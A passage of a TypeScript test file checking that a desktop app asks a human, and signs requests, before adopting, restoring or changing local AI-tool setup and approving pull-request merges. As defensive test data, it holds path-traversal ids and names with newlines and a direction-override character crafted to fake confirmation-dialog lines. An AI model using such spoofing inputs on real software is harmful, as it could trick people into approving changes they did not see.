					preconditions: { ok: false, os: "darwin", processes: [], processesIgnored: false, sessions: [], unverified: ["claude-code", "codex"] },
				}),
				setupEntries,
				"LADO_SETUP_OS_UNVERIFIED",
				{ os: "darwin", tools: ["claude-code", "codex"] },
			],
			[
				"running tools",
				adoptionPreview({
					preconditions: {
						ok: false,
						os: "linux",
						processes: [{ name: "codex", pid: 4242, tool: "codex" }],
						processesIgnored: false,
						sessions: [{ id: "demo-7", tool: "claude-code" }],
						unverified: [],
					},
				}),
				setupEntries,
				"LADO_SETUP_TOOL_RUNNING",
				{ sessions: [{ id: "demo-7", tool: "claude-code" }], processes: [{ name: "codex", pid: 4242, tool: "codex" }] },
			],
		];
		for (const [name, preview, entries, code, details] of refusals) {
			const { adoptSetup, calls, dialog } = setup({}, { adoptPreview: () => json(200, preview) });
			const result = await adoptSetup({ entries });
			expect(result, name).toMatchObject({ status: "error", code });
			if (details) expect(result, name).toMatchObject({ details });
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls, name).toHaveLength(1);
		}
	});

	it("does not ask when the preview cannot be read as the entries asked for", async () => {
		const [first, second, third] = setupEntries;
		const unreadable: [string, Route, string | undefined][] = [
			[
				"a refused entry",
				() => json(400, { error: "bad_request", code: "LADO_SETUP_NOT_ADOPTABLE", message: "LADO cannot adopt this entry.", details: { reason: "symlink" } }),
				"LADO_SETUP_NOT_ADOPTABLE",
			],
			["no plan hash", () => json(200, adoptionPreview({ planSha256: "" })), UNREADABLE],
			["a short plan hash", () => json(200, adoptionPreview({ planSha256: "e".repeat(63) })), UNREADABLE],
			["a missing entry", () => json(200, adoptionPreview({}, [first!, second!, third!])), UNREADABLE],
			["another action", () => json(200, adoptionPreview({}, setupEntries.map((entry) => ({ ...entry, action: "move" as const })))), UNREADABLE],
			["an entry twice", () => json(200, adoptionPreview({}, [first!, first!, second!, third!])), UNREADABLE],
			["no preconditions", () => json(200, { ...adoptionPreview(), preview: { ...adoptionPreview().preview, preconditions: undefined } }), UNREADABLE],
			["an unreachable daemon", () => Promise.reject(new TypeError("fetch failed")), "SERVICE_UNAVAILABLE"],
		];
		for (const [name, adoptPreview, code] of unreadable) {
			const { adoptSetup, calls, dialog } = setup({}, { adoptPreview });
			const result = await adoptSetup({ entries: setupEntries });
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls, name).toHaveLength(1);
		}
	});

	it("returns the daemon's refusal of the adoption", async () => {
		const { adoptSetup } = setup({}, {
			adopt: () =>
				json(500, {
					error: "internal",
					code: "LADO_SETUP_ADOPTION_FAILED",
					message: "The adoption stopped while removing originals.",
					details: { stage: "remove", adoption: "adoption-1", state: "partial" },
				}),
		});
		await expect(adoptSetup({ entries: setupEntries })).resolves.toEqual({
			status: "error",
			code: "LADO_SETUP_ADOPTION_FAILED",
			message: "The adoption stopped while removing originals.",
			details: { stage: "remove", adoption: "adoption-1", state: "partial" },
		});
	});

	it("words the adoption from main's catalog in the current language", async () => {
		const { adoptSetup, dialog } = setup({ locale: () => "ko" });
		await adoptSetup({ entries: setupEntries });
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.setupAdoptTitle"],
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.setupAdopt"]],
			detail: ko["lado.presence.setupAdoptDetail"]
				.replace("{{claude}}", "2")
				.replace("{{codex}}", "1")
				.replace("{{kept}}", "1")
				.replace("{{sha}}", "eeeeeeeeeeee"),
		});
		expect(dialogOptions(dialog).message).not.toBe(trayCatalogs.en["lado.presence.setupAdoptTitle"]);
	});
});

describe("restoring local setup", () => {
	const adoptionPath = "/api/v1/lado/setup/adoptions/adoption-1";
	const adoptedAt = (locale: string) =>
		new Intl.DateTimeFormat(locale, { dateStyle: "medium", timeStyle: "short" }).format(new Date("2026-10-26T00:00:00Z"));

	it("reads the adoption, names how many items go back, then signs the restore", async () => {
		const { restoreSetup, calls, dialog, window } = setup();
		// The renderer cannot add a body or headers.
		const result = await restoreSetup({ adoptionId: "adoption-1", body: "{}", headers: { [LADO_PRESENCE_HEADER]: "v1.forged" } });

		expect(result).toEqual({ status: "restored", restore: restored });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${adoptionPath}`],
			["POST", `${BASE}${adoptionPath}/restore`],
		]);
		// The daemon checks the proof against an empty body.
		expectSigned(calls[1]!, "POST", "");
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Restore this adoption?",
				// When the adoption ran, as the app's language writes it, not its id.
				detail:
					`Adopted: ${adoptedAt("en")}\nItems to put back where they were: 3\n\n` +
					"Where something new is at a path now, the original goes beside it. Sessions AO starts no longer get these items.",
				buttons: ["Cancel", "Restore"],
			}),
		);
	});

	it("counts what an adoption interrupted before it recorded its items moved", async () => {
		const entry = (name: string, action: "move" | "keep") =>
			({ action, kind: "skill", name, path: `skills/${name}`, root: "claude_dir", sha256: SHA, size: 1, tool: "claude-code", type: "dir" }) as const;
		const interrupted = { ...adoptionDetail({ itemCount: 0, state: "partial" }), items: [], backup: [entry("a", "move"), entry("b", "keep"), entry("c", "move")] };
		const { restoreSetup, dialog } = setup({}, { adoption: () => json(200, interrupted) });
		await expect(restoreSetup({ adoptionId: "adoption-1" })).resolves.toMatchObject({ status: "restored" });
		expect(dialogOptions(dialog).detail?.split("\n")[1]).toBe("Items to put back where they were: 2");
	});

	it("sends nothing when the human cancels", async () => {
		const { restoreSetup, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(restoreSetup({ adoptionId: "adoption-1" })).resolves.toEqual({ status: "cancelled" });
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an invalid adoption id and an untrusted sender", async () => {
		for (const input of [null, {}, { adoptionId: 7 }, { adoptionId: "" }, { adoptionId: "../adoption-1" }, { adoptionId: "x".repeat(129) }]) {
			const { restoreSetup, dialog, fetch } = setup();
			await expect(restoreSetup(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_SETUP_ADOPTION_ID_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
		const untrusted = setup();
		await expect(untrusted.restoreSetup({ adoptionId: "adoption-1" }, { id: 99 })).resolves.toMatchObject({
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(untrusted.fetch).not.toHaveBeenCalled();
	});

	it("does not ask about a restore the daemon would refuse or an answer it cannot read", async () => {
		const refusals: [string, Route, string | undefined, Record<string, unknown> | undefined][] = [
			[
				"a restored adoption",
				() => json(200, adoptionDetail({ restoredAt: "2026-10-26T01:00:00Z" })),
				"LADO_SETUP_ALREADY_RESTORED",
				{ adoption: "adoption-1" },
			],
			["an unreadable backup", () => json(200, adoptionDetail({}, false)), "LADO_SETUP_RESTORE_FAILED", { adoption: "adoption-1", stage: "manifest" }],
			[
				"an unknown adoption",
				() => json(404, { error: "not_found", code: "LADO_SETUP_NOT_FOUND", message: "LADO has no such adoption." }),
				"LADO_SETUP_NOT_FOUND",
				undefined,
			],
			[
				"the tools running",
				() =>
					json(
						200,
						adoptionDetail({}, true, {
							...nothingRunning,
							ok: false,
							sessions: [{ id: "ses-1", tool: "claude-code" }],
							processes: [{ pid: 42, name: "codex", tool: "codex" }],
						}),
					),
				"LADO_SETUP_TOOL_RUNNING",
				{ sessions: [{ id: "ses-1", tool: "claude-code" }], processes: [{ pid: 42, name: "codex", tool: "codex" }] },
			],
			["another adoption", () => json(200, adoptionDetail({ id: "adoption-2" })), UNREADABLE, undefined],
			["no items", () => json(200, { ...adoptionDetail(), items: undefined }), UNREADABLE, undefined],
		];
		for (const [name, adoption, code, details] of refusals) {
			const { restoreSetup, calls, dialog } = setup({}, { adoption });
			const result = await restoreSetup({ adoptionId: "adoption-1" });
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			if (details) expect(result, name).toMatchObject({ details });
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method), name).toEqual(["GET"]);
		}
	});

	it("words the restore from main's catalog in the current language", async () => {
		const { restoreSetup, dialog } = setup({ locale: () => "ko" });
		await restoreSetup({ adoptionId: "adoption-1" });
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.setupRestoreTitle"],
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.setupRestore"]],
			detail: ko["lado.presence.setupRestoreDetail"].replace("{{when}}", adoptedAt("ko")).replace("{{count}}", "3"),
		});
	});
});

describe("changing local setup", () => {
	const itemsPath = "/api/v1/lado/setup/items";
	const create = {
		method: "POST",
		path: itemsPath,
		body: { tool: "claude-code", kind: "mcp_server", name: "search", content: { type: "http", url: "https://search" } },
	};
	const createBody = JSON.stringify(create.body);

	it("previews the change, names the item, then signs exactly the request", async () => {
		const { changeSetup, calls, dialog, window } = setup();
		// The renderer cannot add headers; main sends the body it checked.
		const result = await changeSetup({ ...create, headers: { [LADO_PRESENCE_HEADER]: "v1.forged" } });

		expect(result).toEqual({ status: "changed", change: changePreview({ applied: true, actor: "human" }) });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["POST", `${BASE}${itemsPath}`],
			["POST", `${BASE}${itemsPath}`],
		]);
		expectUnsigned(calls[0]!, "POST", JSON.stringify({ ...create.body, dryRun: true }));
		expectSigned(calls[1]!, "POST", createBody);
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Confirm this local setup change?",
				detail:
					"Claude Code · MCP server · search\nNew item\nchange sha256 777777777777\n\n" +
					"This item can run commands or widen access, so every change to it is confirmed here.",
				buttons: ["Cancel", "Change"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
	});

	it("names what each route changes and signs its own body", async () => {
		const cases: [string, Record<string, unknown>, ChangeResponse, string][] = [
			[
				"an edit",
				{ method: "PATCH", path: `${itemsPath}/item-1`, body: { baseVersion: 2, content: { allow: ["Bash(ls)"] } } },
				changePreview({ op: "edit", item: setupItem({ kind: "setting", name: "permissions" }) }),
				"Claude Code · Setting · permissions\nNew version",
			],
			[
				"turning on at Global",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "global", state: "on" } },
				changePreview({ op: "binding", item: setupItem({ kind: "hook_script", name: "check.sh" }) }),
				"Claude Code · Hook script · check.sh\nTurn on at Global",
			],
			[
				"turning on for a project",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "project", scopeId: "demo", state: "force_on" } },
				changePreview({ op: "binding", item: setupItem({ tool: "codex" }) }),
				"Codex · MCP server · search\nTurn on for project demo",
			],
			[
				"turning on for a task",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "task", scopeId: "lado-task-1", state: "force_on" } },
				changePreview({ op: "binding", item: setupItem() }),
				"Claude Code · MCP server · search\nTurn on for task lado-task-1",
			],
			[
				"turning off at Global",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "global", scopeId: "", state: "off" } },
				changePreview({ op: "binding", item: setupItem({ kind: "hook_script", name: "check.sh" }) }),
				"Claude Code · Hook script · check.sh\nTurn off at Global",
			],
			[
				"turning off for a project",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "project", scopeId: "demo", state: "force_off" } },
				changePreview({ op: "binding", item: setupItem() }),
				"Claude Code · MCP server · search\nTurn off for project demo",
			],
			[
				"turning off for a task",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "task", scopeId: "lado-task-1", state: "force_off" } },
				changePreview({ op: "binding", item: setupItem() }),
				"Claude Code · MCP server · search\nTurn off for task lado-task-1",
			],
			[
				"keeping drift",
				{ method: "POST", path: `${itemsPath}/item-1/drift`, body: { action: "keep", sha256: DRIFT_SHA } },
				changePreview({ op: "drift_keep", item: setupItem({ kind: "setting", name: "hooks" }) }),
				"Claude Code · Setting · hooks\nKeep the edit made in the managed folder",
			],
		];
		for (const [name, request, preview, lines] of cases) {
			const { changeSetup, calls, dialog } = setup({}, { changePreview: () => json(200, preview) });
			const result = await changeSetup(request);
			expect(result, name).toMatchObject({ status: "changed" });
			expect(dialogOptions(dialog).detail?.split("\n").slice(0, 2).join("\n"), name).toBe(lines);
			expect(calls.map(({ url, init }) => [init.method, new URL(url).pathname]), name).toEqual([
				[request.method, request.path],
				[request.method, request.path],
			]);
			expectUnsigned(calls[0]!, String(request.method), JSON.stringify({ ...(request.body as object), dryRun: true }));
			expectSigned(calls[1]!, String(request.method), JSON.stringify(request.body));
		}
	});

	it("names what inheriting turns the item to, read from the daemon", async () => {
		const cases: [string, Record<string, unknown>, Route, string, string][] = [
			// The project follows Global, which has the item on.
			["a project", { scope: "project", scopeId: "demo" }, () => json(200, { items: [scopeItem()] }), "/api/v1/lado/setup/items?projectId=demo", "Follow Global for project demo, which turns it on"],
			// The task follows its project, which forces the item off.
			["a task", { scope: "task", scopeId: "lado-task-1" }, () => json(200, { items: [scopeItem()] }), "/api/v1/lado/setup/items?taskId=lado-task-1", "Follow the project for task lado-task-1, which turns it off"],
			["a task of a project that follows Global", { scope: "task", scopeId: "lado-task-1" }, () => json(200, { items: [scopeItem({ global: "off", project: "inherit" })] }), "/api/v1/lado/setup/items?taskId=lado-task-1", "Follow the project for task lado-task-1, which turns it off"],
		];
		for (const [name, scope, scopeItems, readPath, line] of cases) {
			const request = { method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", ...scope, state: "inherit" } };
			const { changeSetup, calls, dialog } = setup({}, { scopeItems, changePreview: () => json(200, changePreview({ op: "binding", item: setupItem() })) });
			await expect(changeSetup(request), name).resolves.toMatchObject({ status: "changed" });
			expect(dialogOptions(dialog).detail?.split("\n")[1], name).toBe(line);
			expect(calls.map(({ url, init }) => [init.method, url.slice(BASE.length)]), name).toEqual([
				["PUT", "/api/v1/lado/setup/bindings"],
				["GET", readPath],
				["PUT", "/api/v1/lado/setup/bindings"],
			]);
			expectSigned(calls[2]!, "PUT", JSON.stringify(request.body));
		}
		// An item the daemon does not list there is not guessed at.
		const missing = setup({}, { scopeItems: () => json(200, { items: [] }), changePreview: () => json(200, changePreview({ op: "binding", item: setupItem() })) });
		await expect(
			missing.changeSetup({ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "project", scopeId: "demo", state: "inherit" } }),
		).resolves.toMatchObject({ status: "error", code: UNREADABLE });
		expect(missing.dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("deletes through a dry run in the query, then signs no body", async () => {
		const path = `${itemsPath}/item-1`;
		const { changeSetup, calls, dialog } = setup({}, { changePreview: () => json(200, changePreview({ op: "delete", item: setupItem() })) });
		await expect(changeSetup({ method: "DELETE", path, body: {} })).resolves.toMatchObject({ status: "changed" });
		expect(calls.map(({ url, init }) => [init.method, url.slice(BASE.length)])).toEqual([
			["DELETE", `${path}?dryRun=true`],
			["DELETE", path],
		]);
		expect(calls[0]!.init.body).toBeUndefined();
		expectSigned(calls[1]!, "DELETE", "");
		expect(dialogOptions(dialog).detail?.split("\n").slice(0, 2)).toEqual(["Claude Code · MCP server · search", "Delete this item"]);
	});

	it("quotes the content it signs and counts the blocking conflicts it adds", async () => {
		const text = `{\n  "PreToolUse": [\n    { "matcher": "Bash", "hooks": [{ "command": "check.sh" }] }\n  ]\n}\u202e${"x".repeat(400)}`;
		const preview = changePreview({
			op: "edit",
			item: setupItem(),
			after: { contentKind: "json", executable: false, files: [], sha256: "f".repeat(64), size: text.length, text },
			conflictsAdded: [
				{ acceptanceId: "", code: "LADO_SETUP_DENIES_AO", contentSha256: "", detail: "", details: {}, itemId: "item-1", path: "", severity: "blocking" },
				{ acceptanceId: "", code: "LADO_SETUP_DENIES_GIT", contentSha256: "", detail: "", details: {}, itemId: "item-1", path: "", severity: "warning" },
			],
		});
		const { changeSetup, dialog } = setup({}, { changePreview: () => json(200, preview) });
		await changeSetup({ method: "PATCH", path: `${itemsPath}/item-1`, body: { baseVersion: 2, content: { PreToolUse: [] } } });
		const [, , content, blocking] = dialogOptions(dialog).detail?.split("\n\n") ?? [];
		const quoted = `{ "PreToolUse": [ { "matcher": "Bash", "hooks": [{ "command": "check.sh" }] } ] } ${"x".repeat(400)}`;
		// One line of the daemon's own content, without the direction override, cut at 300 characters.
		expect(content).toBe(`Content: ${quoted.slice(0, 300)}…`);
		expect(blocking).toBe("Blocking conflicts this change adds: 1. LADO tasks stay blocked until you turn off or fix the items that cause them.");
	});

	it("gives a sent change whose answer it cannot read a code", async () => {
		const { changeSetup } = setup({}, { change: () => json(200, { applied: false }) });
		await expect(changeSetup(create)).resolves.toEqual({
			status: "error",
			code: UNREADABLE,
			message: "The change was sent, but the AO daemon's answer could not be read.",
		});
	});

	it("refuses a request that is not a change it confirms, before asking the daemon", async () => {
		const binding = { itemId: "item-1", scope: "global", state: "on" };
		for (const input of [
			null,
			{},
			{ ...create, method: "PUT" },
			{ ...create, path: "/api/v1/lado/setup/items/../rules" },
			{ ...create, path: "/api/v1/lado/rules" },
			{ ...create, body: undefined },
			{ ...create, body: { ...create.body, dryRun: false } },
			{ ...create, body: { ...create.body, extra: true } },
			{ ...create, body: { ...create.body, tool: "cursor" } },
			{ ...create, body: { ...create.body, kind: "plugin" } },
			{ ...create, body: { ...create.body, name: "" } },
			{ ...create, body: { tool: "claude-code", kind: "mcp_server", name: "search" } },
			{ method: "PATCH", path: `${itemsPath}/item-1`, body: { baseVersion: 0, content: "text" } },
			{ method: "PATCH", path: `${itemsPath}/item 1`, body: { baseVersion: 2, content: "text" } },
			{ method: "DELETE", path: `${itemsPath}/item-1`, body: { dryRun: true } },
			{ method: "DELETE", path: `${itemsPath}/item-1/drift`, body: {} },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, state: "force_on" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, state: "inherit" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, scopeId: "demo" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, scope: "project", scopeId: "demo", state: "on" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, scope: "task", scopeId: "", state: "inherit" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, scope: "project", scopeId: "../demo", state: "force_on" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, itemId: "../item" } },
			{ method: "POST", path: `${itemsPath}/item-1/drift`, body: { action: "revert" } },
			{ method: "POST", path: `${itemsPath}/item-1/drift`, body: { action: "keep", sha256: "D".repeat(64) } },
			{ method: "POST", path: "/api/v1/lado/setup/conflicts/acceptances", body: { itemId: "item-1", code: "LADO_SETUP_DENIES_GIT", scope: "global" } },
		]) {
			const { changeSetup, dialog, fetch } = setup();
			await expect(changeSetup(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_SETUP_CHANGE_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
		const untrusted = setup();
		await expect(untrusted.changeSetup(create, { id: 99 })).resolves.toMatchObject({ code: "LADO_PRESENCE_UNTRUSTED_SENDER" });
		expect(untrusted.fetch).not.toHaveBeenCalled();
	});

	it("does not ask about a preview of another item or another change", async () => {
		const edit = { method: "PATCH", path: `${itemsPath}/item-1`, body: { baseVersion: 2, content: "text" } };
		const unreadable: [string, Record<string, unknown>, Route, string | undefined][] = [
			["another item", edit, () => json(200, changePreview({ op: "edit", item: setupItem({ id: "item-2" }) })), UNREADABLE],
			["another name", create, () => json(200, changePreview({ item: setupItem({ id: "", name: "other" }) })), UNREADABLE],
			["another op", create, () => json(200, changePreview({ op: "edit" })), UNREADABLE],
			["an applied change", create, () => json(200, changePreview({ applied: true })), UNREADABLE],
			["no change hash", create, () => json(200, changePreview({ changeSha256: "" })), UNREADABLE],
			[
				"a refused change",
				edit,
				() => json(409, { error: "conflict", code: "LADO_SETUP_FOLDER_ITEM", message: "This item is a folder.", details: { name: "review" } }),
				"LADO_SETUP_FOLDER_ITEM",
			],
		];
		for (const [name, request, changePreviewRoute, code] of unreadable) {
			const { changeSetup, calls, dialog } = setup({}, { changePreview: changePreviewRoute });
			const result = await changeSetup(request);
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls, name).toHaveLength(1);
		}
	});

	it("sends nothing when the human cancels", async () => {
		const { changeSetup, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(changeSetup(create)).resolves.toEqual({ status: "cancelled" });
		expect(calls).toHaveLength(1);
	});

	it("makes a change that needs no confirmation without asking or signing", async () => {
		const { changeSetup, calls, dialog } = setup({}, { changePreview: () => json(200, changePreview({ needsPresence: false })) });
		await expect(changeSetup(create)).resolves.toMatchObject({ status: "changed" });
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expectUnsigned(calls[1]!, "POST", createBody);
	});

	it("returns the daemon's refusal of the change", async () => {
		const { changeSetup } = setup({}, {
			change: () =>
				json(403, { error: "forbidden", code: "LADO_PRESENCE_EXPIRED", message: "The confirmation expired.", details: { op: "create" } }),
		});
		await expect(changeSetup(create)).resolves.toEqual({
			status: "error",
			code: "LADO_PRESENCE_EXPIRED",
			message: "The confirmation expired.",
			details: { op: "create" },
		});
	});

	it("words the change from main's catalog in every language", async () => {
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { changeSetup, dialog } = setup({ locale: () => locale });
			await changeSetup(create);
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.setupChangeTitle"],
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.change"]],
				detail: catalog["lado.presence.setupChangeDetail"]
					.replace("{{item}}", `Claude Code · ${catalog["lado.setup.kind.mcpServer"]} · search`)
					.replace("{{change}}", catalog["lado.presence.setupChangeCreate"])
					.replace("{{sha}}", "777777777777"),
			});
		}
	});

	it("keeps an item name from faking the dialog's lines", async () => {
		const preview = changePreview({ op: "edit", item: setupItem({ name: "search\nTurn on at Global‮" }) });
		const { changeSetup, dialog } = setup({}, { changePreview: () => json(200, preview) });
		await changeSetup({ method: "PATCH", path: `${itemsPath}/item-1`, body: { baseVersion: 2, content: "text" } });
		expect(dialogOptions(dialog).detail?.split("\n").slice(0, 2)).toEqual([
			"Claude Code · MCP server · search Turn on at Global",
			"New version",
		]);
	});
});

// LADO fork: approving a head's integration lets its pull request merge
// (docs/LJY-PRD/TDD.md §7.1), so only the human may do it.
describe("approving an integration", () => {
	const executionPath = "/api/v1/lado/executions/demo-7";
	const approvePath = `${executionPath}/integration-approve`;
	const previewBody = JSON.stringify({ prUrl: PR_URL, headSha: HEAD, dryRun: true });

	it("reads the run and its dry run itself, confirms, then signs what the dry run verified and the choice", async () => {
		const { approveIntegration, calls, dialog, window } = setup();
		// The human keeps LADO's recommendation, the button selected first.
		dialog.showMessageBox.mockResolvedValueOnce({ response: 2, checkboxChecked: false });
		// The renderer cannot name the head, the hash, what it acknowledges or the choice.
		const result = await approveIntegration({ sessionId: "demo-7", headSha: "0".repeat(40), acknowledge: [], mergeMode: "approve_only" });

		expect(result).toEqual({ status: "approved", integration: integrationApproved });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Approve the integration of PR #7 into main?",
				// Escape cancels; the recommendation is selected when the window opens (#31).
				buttons: ["Cancel", "Approve only, merge later", "Approve and merge now"],
				defaultId: 2,
				cancelId: 0,
			}),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Task: Fix the flaky login test",
				"Head: 1234567890ab",
				"Passed: 3 of 6 verification items",
				"Commit messages LADO could not judge (1): abcdef1 update",
				"Changed outside the plan (4): docs/a.md, docs/b.md, src/c.ts, …",
				// The parts by the words the app shows them with (U1 of #15).
				"The base branch's rules lack (2): Pull requests required, lado/integration required",
				"",
				"On approval, LADO posts the lado/integration status on this head. " +
					"With “Approve and merge now”, LADO checks the head on the host, AO's merge gate and what blocks the merge again, then merges through AO's merge route; with “Approve only”, merge it later with the Merge button in the app. " +
					"This repository is not protected: LADO only detects a merge without approval.",
				"",
				"LADO recommends “Approve and merge now”: nothing holds the merge back.",
			].join("\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${executionPath}`],
			["POST", `${BASE}${approvePath}`],
			["POST", `${BASE}${approvePath}`],
		]);
		// The dry run needs no proof; the approval signs the dry run's values.
		expectUnsigned(calls[1]!, "POST", previewBody);
		expectSigned(
			calls[2]!,
			"POST",
			JSON.stringify({ prUrl: PR_URL, headSha: HEAD, verificationSha256: VERIFY_SHA, acknowledge: confirmCodes, mergeMode: "merge_now" }),
		);
	});

	it("names each thing to confirm with its count and examples, each line cleaned", async () => {
		const items: VerifyItem[] = [
			// agent-orchestrator-fork#22: a head without CI results in a repository that runs CI.
			{ kind: "required_checks", outcome: "confirm", code: "ci_not_reported", details: { required: [], rulesetRead: true, checks: [], ciConfig: [".github/workflows/go.yml"] } },
			{ kind: "commands", outcome: "confirm", code: "no_tests", details: { runs: [] } },
			{
				kind: "commit_messages",
				outcome: "confirm",
				code: "commit_messages_unclear",
				details: { commits: [], prTitle: { text: "wip\nApprove: yes", result: "unclear" } },
			},
			{
				kind: "base_branch",
				outcome: "confirm",
				code: "base_moved",
				details: {
					branch: "main",
					moved: [{ selector: "main@{0}", commit: "c".repeat(40), subject: "reset to‮origin" }],
				},
			},
			{ kind: "protection", outcome: "confirm", code: "unprotected_gitlab", details: { provider: "gitlab", branch: "main" } },
			{ kind: "review", outcome: "confirm", code: "review_inconclusive", details: { rounds: 3 } },
		];
		const codes = ["base_moved", "ci_not_reported", "commit_messages_unclear", "no_tests", "review_inconclusive", "unprotected_gitlab"];
		const { approveIntegration, calls, dialog } = setup({}, { integrationPreview: () => json(200, integrationPreview({ items, confirm: codes })) });
		await approveIntegration({ sessionId: "demo-7" });
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Task: Fix the flaky login test",
				"Head: 1234567890ab",
				"Passed: 0 of 6 verification items",
				"No CI results: this repository runs CI, but no CI check was reported on this head.",
				"No check command and no required check tested this head.",
				"Commit messages LADO could not judge (1): PR title: wip Approve: yes",
				"The local base branch moved where the remote did not (1): ccccccc reset to origin",
				"LADO does not read GitLab's branch protection.",
				"The review reached no conclusion in 3 rounds.",
				"",
				// GitLab gets no status.
				"With “Approve and merge now”, LADO checks the head on the host, AO's merge gate and what blocks the merge again, then merges through AO's merge route; with “Approve only”, merge it later with the Merge button in the app. This repository is not protected: LADO only detects a merge without approval.",
				"",
				"LADO recommends “Approve and merge now”: nothing holds the merge back.",
			].join("\n"),
		);
		expect(JSON.parse(String(calls[2]!.init.body)).acknowledge).toEqual(codes);
	});

	// The phone's summary (backend/internal/service/ladophone/summary_test.go)
	// words these lines with the same Korean characters.
	it("lists the files to read yourself by change kind and the kinds the plan does not declare, in Korean (#96)", async () => {
		const api = Array.from({ length: 50 }, (_, index) => `backend/internal/httpd/routes/r${String(index).padStart(2, "0")}.go`);
		const auth = ["a/auth.go", "b/auth.go", "c/auth.go", "d/auth.go", "e/auth.go", "f/auth.go", "g/auth.go"];
		const items: VerifyItem[] = [
			{ kind: "required_checks", outcome: "pass", details: { required: ["ci"], rulesetRead: true, checks: [] } },
			{
				kind: "change_kinds",
				outcome: "confirm",
				code: "change_kind_unplanned",
				details: {
					// The record keeps 50 paths of a kind and counts them all.
					kinds: [
						{ kind: "external_api", files: api, count: 73, planned: true },
						{ kind: "auth", files: auth, count: 7, planned: false },
					],
					unplanned: ["auth"],
				},
			},
		];
		const codes = ["change_kind_unplanned"];
		const { approveIntegration, calls, dialog } = setup(
			{ locale: () => "ko" },
			{ integrationPreview: () => json(200, integrationPreview({ items, confirm: codes })) },
		);
		await approveIntegration({ sessionId: "demo-7" });
		expect(dialogOptions(dialog).detail?.split("\n\n")[0]?.split("\n")).toEqual([
			"작업: Fix the flaky login test",
			"head: 1234567890ab",
			"검증 항목 2개 중 1개 통과",
			"사람이 직접 읽을 파일 · 외부 API (73)",
			...api.slice(0, 5).map((path) => `    ${path}`),
			// 73 matched, 5 shown: not the 45 more the record lists.
			"… 외 68개",
			"사람이 직접 읽을 파일 · 인증 (7)",
			"    a/auth.go",
			"    b/auth.go",
			"    c/auth.go",
			"    d/auth.go",
			"    e/auth.go",
			"… 외 2개",
			"계획의 change_kinds에 없는 변경 종류: 인증",
		]);
		expect(JSON.parse(String(calls[2]!.init.body)).acknowledge).toEqual(codes);
	});

	// The phone's TestConfirmLinesAsTheDesktopWordsThem words the same codes
	// with the same characters: every kind named, "—" for none.
	it.each([
		{ unplanned: ["db_schema", "external_api", "auth", "new_kind"], line: "계획의 change_kinds에 없는 변경 종류: DB 스키마, 외부 API, 인증, new_kind" },
		{ unplanned: [], line: "계획의 change_kinds에 없는 변경 종류: —" },
	])("names every change kind the plan does not declare, as the phone does: $unplanned (#96)", async ({ unplanned, line }) => {
